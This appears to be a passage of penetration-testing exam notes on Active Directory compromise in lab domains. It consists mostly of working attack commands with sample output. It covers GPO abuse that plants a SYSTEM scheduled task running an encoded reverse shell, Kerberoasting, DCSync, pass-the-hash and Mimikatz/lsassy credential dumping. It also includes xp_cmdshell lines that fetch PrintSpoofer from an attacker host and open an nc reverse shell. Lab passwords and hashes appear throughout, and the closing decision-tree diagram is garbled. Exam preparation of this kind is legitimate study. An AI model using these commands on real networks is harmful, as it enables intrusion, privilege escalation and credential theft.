> Its configuration file name is `ScheduledTasks.xml`.
>
> #### Step 2: Create or edit the `ScheduledTasks.xml` file
>
> If this file does not exist, you must create it, and if it exists, you must add a new `<Task>` section to it. The content of this file should look something like this (I've highlighted the important parts):
>
> ```xml
> <ScheduledTasks clsid="{CC63F200-7309-4ba0-B744-DE34E855577D}">
>   <Task clsid="{02920531-1540-4f35-9c80-b258674d75b7}"
>         name="UpdateSupport"
>         image="0"
>         changed="2026-05-11 12:00:00"
>         uid="{D7A1...}">
>     <Properties action="C" name="UpdateSupport" runAs="NT AUTHORITY\System" logonType="S4U">
>       <Command>
>         <Command>powershell.exe</Command>
>         <Arguments>-e <BASE64_REVERSE_SHELL></Arguments>
>       </Command>
>     </Properties>
>   </Task>
> </ScheduledTasks>
> ```
> #### Step 3: Upload the file to SYSVOL
>
> Since Charlotte has edit access, you can copy the file to the network path through your own shell (Evil-WinRM):
> ```powershell
> # Copy the manipulated XML file to the policy path in the domain controller
> copy C:\Temp\ScheduledTasks.xml \\secura.yzx\SYSVOL\secura.yzx\Policies\{31b2f340-016d-11d2-945f-00c04fb984f9}\Machine\Preferences\ScheduledTasks\ScheduledTasks.xml
> ```
>
> ### 🛠️ The parameters you need to change:
>
> 1. **`<Command>` and `<Arguments>`:** This is exactly where you place your order.
>
> 2. **`runAs="NT AUTHORITY\System"`:** This part is vital; It means that the command should be executed with the highest level of access.
>
> 3. **`action="C"`:** The letter **C** stands for **Create**. That is, make this task.
>
> 4. **GUID Policy:** In the path you copy, be sure to use the same ID we found earlier (`{31b2f340...}`).
>
> **Quick (manual change of several characters):**
> If the `ScheduledTasks.xml` file already exists and there are other tasks in it, just copy `uid` one of them and **only change a few digits or the last letter randomly** to generate a new code. For example, if the original code is: `{🔑🔑🔑🔑-🔑🔑🔑-🔑🔑🔑-🔑🔑🔑-0000000000A1}`, you change it to: `{🔑🔑🔑🔑-🔑🔑🔑-🔑🔑🔑-🔑🔑🔑-0000000000B5}`
>
> **The basic way with PowerShell (generate completely new code):** You can type this simple command in your PowerShell command line so that Windows itself will generate a valid and completely unique UID for you:
>
> ```powershell
> [guid]::NewGuid().ToString().ToUpper()
> ```



> [!hint]
>
> `\\secura.yzx\SYSVOL\secura.yzx\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf`
>
> ** Edit the file (this is the "manual" part):** He should open this file and add his name in the `[Group Membership]` section:
> ```Ini, TOML
> [Group Membership]
> *S-1-5-32-544__Memberof =
> *S-1-5-32-544__Members = charlotte, Administrator
> ```
> (The number `S-1-5-32-544` is the identification code of the Administrators group).

By default, Windows updates **Group Policy** settings once every 90 minutes.
```powershell
gpupdate /force
```
```powershell
net localgroup administrators
```
Even if you are on the admin list, your current shell may still have limitations. The best thing to do is to log out of Shell and log in again

```powershell
ls \\DC01.secura.yzx\C$
# Or trying to get the hashes of the entire domain
secretsdump.py secura.yzx/eric.wallows:'password'@<DC_IP>
```





# 8. Active Directory

## 8.1 Domain Enumeration

```bash
crackmapexec smb 10.10.10.0/24
crackmapexec smb 10.10.10.20 --users
enum4linux 10.10.10.20
```

**Expected:** List of machines, users, domain.

## 8.2 nxc Multi-Protocol Check

```bash
for proto in smb rdp winrm ssh; do
  nxc $proto TARGET -u 'Eric.Wallows' -p 'EricLikesRunning800'
done
```

## 8.3 nxc WinRM with user/hash list

```bash
nxc winrm TARGET1 TARGET2 -u users.txt -H hashes.txt -t 100
```

## 8.4 nxc Local Auth

```bash
nxc winrm TARGET -u users.txt -p passwords.txt -t 100 --continue-on-success --local-auth
nxc smb TARGET -u administrator -p 'PASS' --local-auth -M lsassy
```

## 8.5 ASREPRoast

```bash
GetNPUsers.py corp.local/user -no-pass -dc-ip 10.10.10.5 -outputfile /tmp/kerb.hashes
john /tmp/kerb.hashes --wordlist=/usr/share/wordlists/rockyou.txt
```

**Expected:** `$PASS`.

## 8.6 Kerberoasting

```bash
impacket-GetUserSPNs -request -dc-ip DC_IP domain/user
hashcat -m 13100 hash.txt /usr/share/wordlists/rockyou.txt --quiet
```

**Sample output:**
```
MSSQL/MS02.corp.local  sql_svc
HTTP/MS01.corp.local   web_svc
```

## 8.7 DCSync (GetChangesAll)

```bash
secretsdump.py CORP.LOCAL/user:$PASS@10.10.10.5 -outputfile /tmp/dc02_dcsync
```

**Expected:** Hash Administrator, krbtgt.

## 8.8 Pass-the-Hash

```bash
psexec.py -hashes 'LM:NT' Administrator@10.10.10.5
```

## 8.9 BloodHound

```bash
bloodhound-python -u user -p $PASS -d corp.local -dc 10.10.10.5 -c all
```

**Expected:** JSON files for BloodHound GUI.

What are you looking for?
- `GetChangesAll` → DCSync
- `GenericAll` → ForceChangePassword
- `WriteDacl` → Add ACL

## 8.10 evil-winrm

```bash
evil-winrm -i TARGET -u USER -p 'PASS'
evil-winrm -i TARGET -u USER -H 'NTLM_HASH'
evil-winrm -i TARGET -P 8888 -u USER -p 'PASS'
evil-winrm -i TARGET -u 'tom_admin' -H '4979d69d4ca66955c075c41cf45f24dc' -P 9999
evil-winrm -i TARGET -P 8888 -u user -p '$PASS'
```

## 8.11 impacket-psexec

```bash
impacket-psexec DOMAIN/USER:PASS@TARGET
impacket-psexec corp.com/sysadmin:password@TARGET
```

## 8.12 MSSQL with windows-auth and xp_cmdshell

```bash
impacket-mssqlclient domain/sql_svc:$PASS@TARGET -windows-auth
```

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami /priv';
```

```sql
EXEC xp_cmdshell 'powershell -c "curl.exe http://LHOST:9999/PrintSpoofer64.exe -o C:\Users\Public\PrintSpoofer64.exe"';
EXEC xp_cmdshell 'C:\Users\Public\PrintSpoofer64.exe -c "nc64.exe LHOST 9999 -e powershell"';
```

## 8.13 Mimikatz

```powershell
.\mimikatz.exe
sekurlsa::logonpasswords
```

## 8.14 LSA Secrets / DefaultPassword / DPAPI / DCC2

```bash
impacket-secretsdump corp.local/User:"Pass"@TARGET
```

**Sample output:**
```
[*] DefaultPassword
corp.local\user:$PASS
[*] Dumping cached domain logon information
corp.local/Administrator:$DCC2$10240#Administrator#...
```

## 8.15 ntdsutil IFM (Domain Controller)

```powershell
ntdsutil "ac i ntds" "ifm" "create full C:\Windows\Tasks\ntds_backup" q q
```

```bash
impacket-secretsdump -ntds ntds_backup/Active\ Directory/ntds.dit -system ntds_backup/registry/SYSTEM LOCAL
```

## 8.16 lsassy

```bash
nxc smb TARGET -u 'USER' -p 'PASS' -M lsassy
```

**Sample output:**
```
LSASSY  TARGET 445 MS01 MS01\Administrator 3c4495bbd678fac8c9d218be4f2bbc7b
LSASSY  TARGET 445 MS01 OSCP\user e728ecbadfb02f51ce8eed753f3ff3fd
LSASSY  TARGET 445 MS01 MS01\Mary.Williams 9a3121977ee93af56ebd0ef4f527a35e
```

## 8.17 Hashcat NTLM

```bash
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt --quiet
```

## 8.18 AD decision tree

```
nxc multi-protocol → creds
→ evil-winrm / psexec
→ whoami /priv
→ Potato / PrintSpoofer / SigmaPotato
→ local admin
→ lsassy / secretsdump / SAM dump
→ hashcat
→ portproxy / ligolo
 → Pivot to MS02/DC
→ Kerberoasting / MSSQL xp_cmdshell
→ ntdsutil / DCSync
```

---


## 8.19 Hash identification and extraction tools (Enumeration & Exploitation)

### 8.19.1 GetUserSPNs.py (Kerberoasting)

This is the most important tool for Kerberoasting attack. When you have the username and password of a normal user, you use this tool to get the hash of services.

- **Usage:** TGS hash extraction for accounts that have SPN.

- **Command:**


```bash
impacket-GetUserSPNs corp.com/user:password -dc-ip 10.10.10.10 -request
```

### 8.19.2 GetNPUsers.py (AS-REP Roasting)

If the user has `Do not require Kerberos preauthentication` settings, you can get his hash without having a password.

- **Usage:** Attacking users whose Pre-Auth is disabled.

- **Command:**


```bash
impacket-GetNPUsers corp.com/ -usersfile users.txt -format hashcat -dc-ip 10.10.10.10
```

---



### 8.19.3 psexec.py

The most classic tool to get shell with **SYSTEM** access.

- **Requirement:** Your user must have administrative access (Local Admin) on the target.

- **Command:**


```bash
impacket-psexec corp.com/administrator:password@10.10.10.10
```
```bash
impacket-psexec -hashes 00000000000000000000000000000000:f0397ec5af49971f6efbdb07877046b3 beccy@172.16.6.240
```


> [!hint]
>
> ```bash
> ┌──(kali㉿kali)-[~/Desktop/machine/medtech/share]
> └─$ impacket-secretsdump -sam sam.save -system system.save LOCAL
> Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies
>
> [*] Target system bootKey: 0x15e1050a6b4a11f2c1ebe8aaa2a80fc5
> [*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
> Administrator:500:aad3b435b51404eeaad3b435b51404ee:b2c03054c306ac8fc5f9d188710b0168:::
> Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
> DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
> WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:6085c974624ef685a86737c960a5d405:::
> corp:1000:aad3b435b51404eeaad3b435b51404ee:2892d26cdf84d7a70e2eb3b9f05c425e:::
> [*] Cleaning up...
> ```
> ```bash
> impacket-psexec -hashes aad3b435b51404eeaad3b435b51404ee:b2c03054c306ac8fc5f9d188710b0168 Administrator@10.10.10.10
> ```
>



### 8.19.4 wmiexec.py

A more stealthy alternative to psexec. This tool does not use port 445 (except for file transfer) and executes commands via WMI. It is less stable but it is less detected by antivirus.

- **Command:**


```bash
impacket-wmiexec corp.com/administrator:password@10.10.10.10
```
```bash
impacket-wmiexec -hashes :2892d26cdf84d7a70e2eb3b9f05c425e Administrator@10.10.10.10
```
### 8.19.5 smbexec.py

Similar to psexec but without uploading the executable file. Creates a temporary service and executes commands through it.

- **Command:**


```bash
impacket-smbexec corp.com/administrator:password@10.10.10.10
```

---



### 8.19.6 secretsdump.py

Impacket's most powerful hash mining tool. If you get admin access on the DC, with this tool you will kill all the hashes of the entire domain.

- **Usage:** Extract hashes of NTDS.dit file, SAM and LSA registry.

- **Command (remote):**


```bash
impacket-secretsdump corp.com/administrator:password@10.10.10.10
```
	 ! => impacket-secretsdump 'sysadmin:CyberPunk2077!@10.10.10.10'
- **Use with Hash (Pass-the-Hash):**


```bash
impacket-secretsdump -hashes :<NTHash> corp.com/administrator@10.10.10.10
```

```bash
impacket-secretsdump -sam SAM -system SYSTEM LOCAL
```
	C:\windows.old\Windows\System32\SAM
	C:/windows.old/Windows/System32/SYSTEM

### 8.19.7 wmiexec.py (continued)

```bash
impacket-wmiexec -hashes aad3b435b51404eeaad3b435b51404ee:b2c03054c306ac8fc5f9d188710b0168 Administrator@10.10.10.10
```

---



### 8.19.8 smbserver.py

The fastest way to transfer files between Linux (attacker) and Windows (victim). Publishes a folder in Linux as an SMB Share on the network.

- **Usage:** Upload tools like `winPEAS.exe` to the target system.

- **Command (in Linux):**


```bash
impacket-smbserver myshare $(pwd) -smb2support -user myuser -password mypass
```

- **Command (in the victim Windows to copy):**


```powershell
copy \\10.10.10.10\myshare\tool.exe C:\temp\tool.exe
```

---



### 8.19.9 ntlmrelayx.py

Used for SMB Relay attacks. If someone is on the network sending SMB traffic, you can relay it to the target system to pick up the slack.

- **Command:**


```bash
impacket-ntlmrelayx -t 10.10.10.10 -smb2support
```

---

### 8.19.10 Summary table for quick recall

|**Tools**| **main goal**                   |**Need a password?**|
|---|---|---|
|**GetUserSPNs**| Kerberoasting                   |Yes (regular user)|
|**GetNPUsers**| AS-REP Roasting                 |No (only user list)|
|**secretsdump**| Extracting all hashes (Dumping) |yes (admin)|
|**psexec / wmiexec**| shell access (RCE)              |Yes (admin/authorized user)|
|**smbserver**| File transfer                   |no|

### 8.19.11 A golden tip for the practical exam

Always try to use the version installed in `/usr/bin/impacket-*` or from the isolated environment (Python venv) so as not to run into problems with libraries. Also, in most of these tools, if you don't have a password but have a hash, you can use the `-hashes` switch for a Pass-the-Hash attack.

Ask a question about the specific parameters of each one!

A guide question: Do you know how to use `secretsdump` output in tools like `hashcat` for final cracking?






### 8.19.12 Enumeration - defining our goals

**Scenario:** Access to the `corp.com` domain with the `stephanie` user obtained through a phishing attack or assumed breach. The purpose of identifying attack paths to reach Domain Admin.

---



### 8.19.13 Active Directory - enumeration using legacy Windows tools

| Command                                              | Machine/server | Explanation                                            |
| ---------------------------------------------------- | ---------- | ------------------------------------------------ |
| `xfreerdp /u:stephanie /d:corp.com /v:10.10.10.10` | Kali Linux | RDP connection to CLIENT75 with user stephanie         |
| `net user /domain`                                   | CLIENT75   | Display all domain users                         |
| `net user jeffadmin /domain`                         | CLIENT75   | Show details of user jeffadmin (member of Domain Admins) |
| `net group /domain`                                  | CLIENT75   | Show all domain groups                        |
| `net group "Sales Department" /domain`               | CLIENT75   | Show the members of the Sales Department group                |

**Result:** Identification of user `jeffadmin` as a member of Domain Admins and users `pete` and `stephanie` in the Sales Department group.

---

### 8.19.14 Enumerating Active Directory using PowerShell and .NET classes

| Command                                                                                          | Machine/server | Explanation                                                                          |
| ------------------------------------------------------------------------------------------------ | ---------- | ------------------------------------------------------------------------------ |
| `powershell -ep bypass`                                                                          | CLIENT75   | Bypassing the Execution Policy to run the script                                    |
| `[System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()`                          | CLIENT75   | Get domain information and identify PDC<br>```PdcRoleOwner        : DC1.corp.com``` |
| `([adsi]'').distinguishedName`                                                                   | CLIENT75   | Get the Distinguished Name of the domain                                                |
| `$PDC = [System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain().PdcRoleOwner.Name` | CLIENT75   | Extract PDC name in variable                                                       |
| `$DN = ([adsi]'').distinguishedName`                                                             | CLIENT75   | Extract DN in variable                                                            |
| `$LDAP = "LDAP://$PDC/$DN"`                                                                      | CLIENT75   | Build full LDAP path                                                            |
**.\enum.ps1**
```bash
$PDC = [System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain().PdcRoleOwner.Name
$DN = ([adsi]'').distinguishedName
$LDAP = "LDAP://$PDC/$DN"
$LDAP
```
**Result:** Creation of dynamic LDAP route: `LDAP://DC1.corp.com/DC=corp,DC=com`

---

### 8.19.15 Adding search functionality to our script

| Command                                                                                                                    | Machine/server | Explanation                                         |
| -------------------------------------------------------------------------------------------------------------------------- | ---------- | --------------------------------------------- |
| `Import-Module .\function.ps1`                                                                                             | CLIENT75   | Import the LDAPSearch function into PowerShell memory   |
| `LDAPSearch -LDAPQuery "(samAccountType=805306368)"`                                                                       | CLIENT75   | Search all domain users                     |
| `LDAPSearch -LDAPQuery "(objectclass=group)"`                                                                              | CLIENT75   | Search all domain groups                    |
| `$sales = LDAPSearch -LDAPQuery "(&(objectCategory=group)(cn=Sales Department))"`                                          | CLIENT75   | Search for the Sales Department group and store in the variable |
| `$sales.properties.member`                                                                                                 | CLIENT75   | Show the members of the Sales Department group             |
| `foreach ($group in $(LDAPSearch -LDAPQuery "(objectCategory=group)")) {$group.properties \| select {$_.cn}, {$_.member}}` | CLIENT75   | Display names and members of all groups                |
| `New-Object System.DirectoryServices.DirectoryEntry($LDAP)`                                                                | CLIENT75   | Create DirectoryEntry to connect to AD         |
| `New-Object System.DirectoryServices.DirectorySearcher($direntry)`                                                         | CLIENT75   | Create a DirectorySearcher for searching            |
| `$dirsearcher.FindAll()`                                                                                                   | CLIENT75   | Run a search and get all the results               |
| `$dirsearcher.filter="samAccountType=805306368"`                                                                           | CLIENT75   | Filter to show only normal users             |

| Script                   | Purpose                                                                                                   |
| ------------------------ | ----------------------------------------------------------------------------------------------------- |
| `enumeration.ps1`        | Basic script to count users with samAccountType filter and display all attributes with nested loops |
| `function.ps1`           | Reusable LDAPSearch function that takes an LDAP query as a parameter and returns the results    |
| `jeffadmin_memberof.ps1` | Filter script on specific user (jeffadmin) to show only membership groups (memberof)                  |
**enumaeration.ps1**
```powershell
$domainObj = [System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()
$PDC = $domainObj.PdcRoleOwner.Name
$DN = ([adsi]'').distinguishedName
$LDAP = "LDAP://$PDC/$DN"

$direntry = New-Object System.DirectoryServices.DirectoryEntry($LDAP)

$dirsearcher = New-Object System.DirectoryServices.DirectorySearcher($direntry)
$dirsearcher.filter="samAccountType=805306368"
$result = $dirsearcher.FindAll()

Foreach($obj in $result)
{
    Foreach($prop in $obj.Properties)
    {
        $prop
    }

    Write-Host "-------------------------------"
}
```
**function.ps1**
```powershell
function LDAPSearch {
    param (
        [string]$LDAPQuery
    )

    $PDC = [System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain().PdcRoleOwner.Name
    $DistinguishedName = ([adsi]'').distinguishedName

    $DirectoryEntry = New-Object System.DirectoryServices.DirectoryEntry("LDAP://$PDC/$DistinguishedName")

    $DirectorySearcher = New-Object System.DirectoryServices.DirectorySearcher($DirectoryEntry, $LDAPQuery)

    return $DirectorySearcher.FindAll()

}
```
**jeffadmin_memberof.ps1**
```powershell
$PDC = [System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain().PdcRoleOwner.Name
$DN = ([adsi]'').distinguishedName
$LDAP = "LDAP://$PDC/$DN"

$direntry = New-Object System.DirectoryServices.DirectoryEntry($LDAP)

$dirsearcher = New-Object System.DirectoryServices.DirectorySearcher($direntry)
$dirsearcher.filter="name=jeffadmin"
$result = $dirsearcher.FindAll()

Foreach($obj in $result)
{
    Foreach($prop in $obj.Properties)
    {
        $prop.memberof
    }

    Write-Host "-------------------------------"
}
```
**Result:** Discovery of nested groups: Sales Department includes Development Department, which includes Management Department of which `jen` is a member.

---

### 8.19.16 AD enumeration with PowerView

| Command                                            | Machine/server | Explanation                                            |
| -------------------------------------------------- | ---------- | ------------------------------------------------ |
| `Import-Module .\PowerView.ps1`                    | CLIENT75   | Import PowerView into memory                       |
| `Get-NetDomain`                                    | CLIENT75   | Display domain information                              |
| `Get-NetUser`                                      | CLIENT75   | Display all users with all attributes           |
| `Get-NetUser \| select cn`                         | CLIENT75   | Display only user names                            |
| `Get-NetUser \| select cn,pwdlastset,lastlogon`    | CLIENT75   | Display users with the date of the last change of password and login |
| `Get-NetGroup \| select cn`                        | CLIENT75   | Display group names                                |
| `Get-NetGroup "Sales Department" \| select member` | CLIENT75   | Show the members of the Sales Department group                |

**Result:** Identification of inactive users to attack and view the structure of groups.

---



### 8.19.17 Enumerating operating systems

| Command                                                                        | Machine/server | Explanation                                  |
| ------------------------------------------------------------------------------ | ---------- | -------------------------------------- |
| `Get-NetComputer`                                                              | CLIENT75   | View all domain computers in detail |
| `Get-NetComputer \| select operatingsystem,dnshostname`                        | CLIENT75   | Display operating systems and names            |
| `Get-NetComputer \| select dnshostname,operatingsystem,operatingsystemversion` | CLIENT75   | Display the exact version of the operating system             |

**Result:** Identify CLIENT76 with Windows 10 Pro (oldest system) and FILES04 and WEB04 servers.

---

### 8.19.18 Getting an overview - permissions and logged on users

| Command                                                                                    | Machine/server | Explanation                                                                                                       |
| ------------------------------------------------------------------------------------------ | ---------- | ----------------------------------------------------------------------------------------------------------- |
| `Find-LocalAdminAccess`                                                                    | CLIENT75   | Domain scan to find local admin access                                                                     |
| `Get-NetSession -ComputerName files04`                                                     | CLIENT75   | Review of logged in users on FILES04                                                                         |
| `Get-NetSession -ComputerName files04 -Verbose`                                            | CLIENT75   | Check with error details                                                                                         |
| `Get-NetSession -ComputerName client74`                                                    | CLIENT75   | Review of CLIENT74 sessions                                                                                      |
| `Get-Acl -Path HKLM:SYSTEM\CurrentControlSet\Services\LanmanServer\DefaultSecurity\ \| fl` | CLIENT75   | Checking registry permissions shows NetSessionEnum<br><br>ACL (Access Control List) for a registry path. |
| Get-NetComputer \| select dnshostname,operatingsystem,operatingsystemversion               | CLIENT75   | This command is from PowerView and takes the list of computers in the domain.                                       |
| `.\PsLoggedon.exe \\files04`                                                               | CLIENT75   | Using PsLoggedOn to find FILES04 logins                                                          |
| `.\PsLoggedon.exe \\web04`                                                                 | CLIENT75   | Review of WEB04 logins                                                                                       |
| `.\PsLoggedon.exe \\client74`                                                              | CLIENT75   | Review of CLIENT74 logins                                                                                    |

**Result:**
- `stephanie` has admin access on CLIENT74
- `jeff` is logged in on FILES04
- `jeffadmin` is logged in on CLIENT74 (a worthwhile goal!)

---

### 8.19.19 Enumeration through service principal names

| Command                                                          | Machine/server | Explanation                             |
| ---------------------------------------------------------------- | ---------- | --------------------------------- |
| `setspn -L iis_service`                                          | CLIENT75   | Display SPNs associated with iis_service |
| `Get-NetUser -SPN \| select samaccountname,serviceprincipalname` | CLIENT75   | Show all users with SPN         |
| `nslookup.exe web04.corp.com`                                    | CLIENT75   | web04 name resolution to IP           |

**Result:** Discovery of SPN `HTTP/web04.corp.com` for user `iis_service`, which represents the web server.

---

### 8.19.20 Enumerating object permissions

| Command                                                                                                                                                                                                                                     | Machine/server | Explanation                                               |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---------- | --------------------------------------------------- |
| `Get-ObjectAcl -Identity stephanie`                                                                                                                                                                                                         | CLIENT75   | Show ACLs for user stephanie                        |
| `Convert-SidToName S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX-1104`                                                                                                                                                                           | CLIENT75   | Convert SID to name                                    |
| `Get-ObjectAcl -Identity "Management Department" \| ? {$_.ActiveDirectoryRights -eq "GenericAll"} \| select SecurityIdentifier,ActiveDirectoryRights`                                                                                       | CLIENT75   | Find GenericAll on Management Department          |
| `"S-1-5-21-..." \| Convert-SidToName`<br><br>`"S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX-512","S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX-1104","S-1-5-32-548","S-1-5-18","S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX-519" \| Convert-SidToName` | CLIENT75   | Convert multiple SIDs to names                                |
| `net group "Management Department" stephanie /add /domain`                                                                                                                                                                                  | CLIENT75   | Add Stephanie to the group (misconfiguration test) |
| `Get-NetGroup "Management Department" \| select member`                                                                                                                                                                                     | CLIENT75   | Confirmation of addition                                     |
| `net group "Management Department" stephanie /del /domain`                                                                                                                                                                                  | CLIENT75   | remove stephanie from the group (cleanup)                     |

**Result:** Discovered misconfiguration: `stephanie` has GenericAll on Management Department which allows to change the group.

---

### 8.19.21 Enumerating domain shares

| Command                                                                       | Machine/server | Explanation                     |
| ----------------------------------------------------------------------------- | ---------- | ------------------------- |
| `Find-DomainShare`                                                            | CLIENT75   | Find all domain shares |
| `ls \\dc1.corp.com\sysvol\corp.com\`                                          | CLIENT75   | List the contents of SYSVOL        |
| `ls \\dc1.corp.com\sysvol\corp.com\Policies\`                                 | CLIENT75   | List of policies             |
| `cat \\dc1.corp.com\sysvol\corp.com\Policies\oldpolicy\old-policy-backup.xml` | CLIENT75   | Reading the old policy file  |
| `gpp-decrypt "+bsY0V3d4/KgX3VJdO/vyepPfAN1zMFTiQDApgR92JE"`                   | Kali Linux | GPP password decryption        |
| `ls \\FILES04\docshare`                                                       | CLIENT75   | docshare share list       |
| `ls \\FILES04\docshare\docs\do-not-share`                                     | CLIENT75   | Do-not-share folder list   |
| `cat \\FILES04\docshare\docs\do-not-share\start-email.txt`                    | CLIENT75   | Read email file         |

**Result:**
- Discover GPP encrypted password: `P@$$w0rd`
- Discover the cleartext password of user `jeff`: `HenchmanPutridBonbon11`

---



### 8.19.22 Collecting data with SharpHound

| Command                                                                                                                                  | Machine/server | Explanation                        |
| ---------------------------------------------------------------------------------------------------------------------------------------- | ---------- | ---------------------------- |
| `powershell -ep bypass`<br>`Import-Module .\Sharphound.ps1`<br>if error:<br>`Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope Process` | CLIENT75   | Import SharpHound           |
| `Get-Help Invoke-BloodHound`                                                                                                             | CLIENT75   | Show SharpHound guide     |
| `Invoke-BloodHound -CollectionMethod All -OutputDirectory C:\Users\stephanie\Desktop\ -OutputPrefix "corp audit"`                        | CLIENT75   | Collect all domain data |
| `ls C:\Users\stephanie\Desktop\`                                                                                                         | CLIENT75   | Display generated files     |
**Service Principal Names**
WSMAN => Evil-WinRM
TERMSRV => RDP

SMB Signing: FALSE => SMB Relay

**Result:** Generation of `corp audit_20240810201601_BloodHound.zip` file for analysis in BloodHound.

---

### 8.19.23 Analysing data using BloodHound

| Command                                                      | Machine/server | Explanation                                 |
| ------------------------------------------------------------ | ---------- | ------------------------------------- |
| `sudo neo4j start`                                           | Kali Linux | Setting up the Neo4j service                |
| `sudo nano /etc/bhapi/bhapi.json`<br>`bloodhound`            | Kali Linux | Running BloodHound                      |
| (Upload Data in GUI)                                         | BloodHound | Upload the SharpHound zip file             |
| (Mark User as Owned for stephanie)                          | BloodHound | Mark stephanie as owned  |
| (Mark Computer as Owned for CLIENT75)                       | BloodHound | Mark CLIENT75 as owned   |
| (Find Shortest Paths to Domain Admins from Owned Principals) | BloodHound | Find the shortest path to Domain Admin |

**Result:** Identification of attack path: CLIENT75 → stephanie → CLIENT74 (AdminTo) → jeffadmin (session) → Domain Admins

---

## 8.20 Decision table: if you see this → go for this attack!

```
┌─────────────────────────────────────────────────────────────  ┐
│ 1. Are you a Domain User but not a Local Admin?               │
└─────────────────────────────────────────────────────────────  ┘
        │
   ┌────┴────                                                   ┐
  yes no
   │                                                            │
   ▼         ▼
┌────────┐  ┌──────────────────────────────────────────────     ┐
│ Go to │ │ 2. Are you in the Domain Admins or Enterprise │ group
│ Are you looking for │ │ Admins?                               │
│ enum   │  └──────────────────────────────────────────────     ┘
│ │                                                             │
│ with │ ┌────┴────                                             ┐
│ Access │ Yes No
Current │ │ │                                                   │
│ (22.2) │    ▼         ▼
└────────┘  ┌────────┐  ┌──────────────────────────────────     ┐
            │ done! │ │ 3. Is it on another car                 │
            │ Are you the target of │ │ Local Admin?            │
            Final │ │ └─────────────────QQ20 QQ──────────────── ┘
            │ Receipt │                                         │
            └────────┘    ┌────┴────                            ┐
                         yes no
                          │                                     │
                          ▼         ▼
                       ┌────────┐  ┌──────────────────────────  ┐
                       │ Go │ │ 4. Do on user/group             │
                       │ to other │ │ GenericAll                │
                       Do you have │ Lateral│ │?                │
                       │Movement│  └──────────────────────────  ┘
                       │ (module │                              │
                       │ next) │ ┌────┴────                     ┐
                       └────────┘ Yes No
                                    │                           │
                                    ▼         ▼
                                 ┌────────┐  ┌──────────        ┐
                                 │ Go │ │ Go                    │
                                 │ to │ │ to                    │
                                 │ Abuse  │  │ BloodHound       │
                                 │Permissions│ │ for            │
                                 │(22.3.4)│ │ find              │
                                 └────────┘ │                   │
                                             │ route            │
                                             │ (22.4)           │
                                             └─────────         ┘
```

---



### 8.20.1 Mode 1: I am only Domain User → Basic Enumeration with net.exe

**Simple story:** You're new, you don't know anything. Look and see what's going on in the domain!

| Step | Where to run it? | Order                                  | Simple reason (how)                                                       |
| :--: | -------------- | -------------------------------------- | ------------------------------------------------------------------------ |
|  1   | **CLIENT75**   | `net user /domain`                     | "Tell me what kind of people are in the domain"                                   |
|  2   | **CLIENT75**   | `net user jeffadmin /domain`           | "Look for this person whose name is Admin" → You can see that he is in Domain Admins! |
|  3   | **CLIENT75**   | `net group /domain`                    | "What teams/groups are in the company"                                      |
|  4   | **CLIENT75**   | `net group "Sales Department" /domain` | "Let's see who is in the sales team"                                          |
|  5   | **CLIENT75**   | `net group "Domain Admins" /domain`    | "Who are the admins of the whole domain" → **The main goal!**                              |

---

### 8.20.2 Mode 2: I want to look more professional → PowerShell + .NET Script

**Simple story:** net.exe doesn't work (for example, it doesn't see nested groups). Let's pull everything out by coding!

| Step | Where to run it? | Order                                                                                | Simple reason (how)                               |
| :--: | -------------- | ------------------------------------------------------------------------------------ | ------------------------------------------------ |
|  1   | **CLIENT75**   | `powershell -ep bypass`                                                              | "Windows allow script execution"                 |
|  2   | **CLIENT75**   | `$domainObj = [System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()` | "Tell me who my domain is and which is the main server (PDC)" |
|  3   | **CLIENT75**   | `$PDC = $domainObj.PdcRoleOwner.Name`                                                | "Get the main server name" → eg DC1.corp.com     |
|  4   | **CLIENT75**   | `$DN = ([adsi]'').distinguishedName`                                                 | "Find domain LDAP address" → DC=corp,DC=com    |
|  5   | **CLIENT75**   | `$LDAP = "LDAP://$PDC/$DN"`                                                          | "Create full LDAP address"                         |
|  6   | **CLIENT75**   | `$direntry = New-Object System.DirectoryServices.DirectoryEntry($LDAP)`              | "Open LDAP"                              |
|  7   | **CLIENT75**   | `$dirsearcher = New-Object System.DirectoryServices.DirectorySearcher($direntry)`    | "Make a search engine"                                |
|  8   | **CLIENT75**   | `$dirsearcher.filter="samAccountType=805306368"`                                     | "Just find users"                          |
|  9   | **CLIENT75**   | `$dirsearcher.FindAll()`                                                             | "Search and find them all!"                         |

---

### 8.20.3 Mode 3: I want it to be easier → PowerView (Ready!)

**Simple story:** Coding is boring. There is a ready tool that does all the work for us!

| Step | Where to run it? | Order | Simple reason (how) |
| :--: | -------------- | ------------------------------------------------------- | -------------------------------------------------------------------- |
|  1   | **CLIENT75** | `cd C:\Tools` | "Go to the tools folder" |
|  2   | **CLIENT75** | `Import-Module .\PowerView.ps1` | "Load PowerView" |
|  3   | **CLIENT75** | `Get-NetDomain` | "Get domain general information" |
|  4   | **CLIENT75** | `Get-NetUser \| select cn` | "Simple list of all users" |
|  5   | **CLIENT75** | `Get-NetUser \| select cn,pwdlastset,lastlogon` | "See who has an old password and who hasn't logged in for a long time" → **Easy target!** |
